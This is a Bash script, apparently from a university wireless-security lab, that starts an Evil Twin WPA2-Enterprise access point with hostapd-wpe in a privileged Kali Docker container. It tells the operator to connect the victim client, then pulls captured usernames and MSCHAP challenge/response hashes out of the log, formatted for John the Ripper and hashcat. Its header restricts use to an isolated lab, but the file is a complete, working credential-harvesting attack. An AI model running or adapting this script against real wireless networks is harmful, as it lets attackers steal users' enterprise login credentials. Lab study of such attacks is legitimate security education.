#!/usr/bin/env bash
# =============================================================================
#  MP7b — Evil Twin WPA2-Enterprise con hostapd-wpe (Kali en Docker)
#  SOLO laboratorio aislado y red propia. SSID de lab distinto al campus.
#  Uso: ./evil_twin.sh [interfaz]   (si se omite, usa el adaptador T2U rtl8821au)
# =============================================================================
set -u
BASE="/home/emilio/Escritorio/Redes Inalambricas/MP7/MP7b"
CONF_SRC="$BASE/conf/evil_twin.conf"
IMG=mp7b-wpe
LOG="$BASE/salidas/hostapd_wpe_$(date +%H%M%S).log"

# 1) Resolver interfaz: argumento, o el T2U (rtl8821au) por driver
IF="${1:-}"
if [ -z "$IF" ]; then
  for d in /sys/class/net/*; do
    drv=$(basename "$(readlink -f "$d/device/driver" 2>/dev/null)" 2>/dev/null)
    [ "$drv" = rtl8821au ] && IF=$(basename "$d")
  done
fi
[ -z "$IF" ] && { echo "No encontré interfaz Wi-Fi (T2U). Pásala como argumento."; exit 1; }
echo "[*] Interfaz AP: $IF"

# 2) Preparar la interfaz (NM no la gestiona, estado limpio, sin power save)
sudo nmcli dev set "$IF" managed no 2>/dev/null
sudo ip link set "$IF" down 2>/dev/null
sudo iw dev "$IF" set type managed 2>/dev/null
sudo ip link set "$IF" up 2>/dev/null
sudo iw dev "$IF" set power_save off 2>/dev/null

# 3) Config con la interfaz correcta (copia temporal)
CONF_RUN=$(mktemp /tmp/evil_XXXX.conf)
sed "s/^interface=.*/interface=$IF/" "$CONF_SRC" > "$CONF_RUN"
echo "[*] SSID: $(grep '^ssid=' "$CONF_RUN" | cut -d= -f2)  canal: $(grep '^channel=' "$CONF_RUN" | cut -d= -f2)"
echo "[*] Log de credenciales -> $LOG"

# 4) Lanzar hostapd-wpe en el contenedor Kali (usa la radio del host)
echo "[*] Levantando Evil Twin. Conecta el cliente víctima a este SSID."
echo "[*] (Ctrl-C para detener)"; echo
sudo docker run --rm --name evil_twin --privileged --net=host \
  -v "$CONF_RUN":/tmp/evil.conf \
  "$IMG" hostapd-wpe /tmp/evil.conf 2>&1 | tee "$LOG"

# 5) limpieza
rm -f "$CONF_RUN"
sudo docker rm -f evil_twin 2>/dev/null
echo; echo "[*] Evil Twin detenido. Credenciales capturadas (si las hubo):"
grep -iE 'username|challenge|response|mschap|jtr|hashcat' "$LOG" 2>/dev/null | sed 's/^/    /'
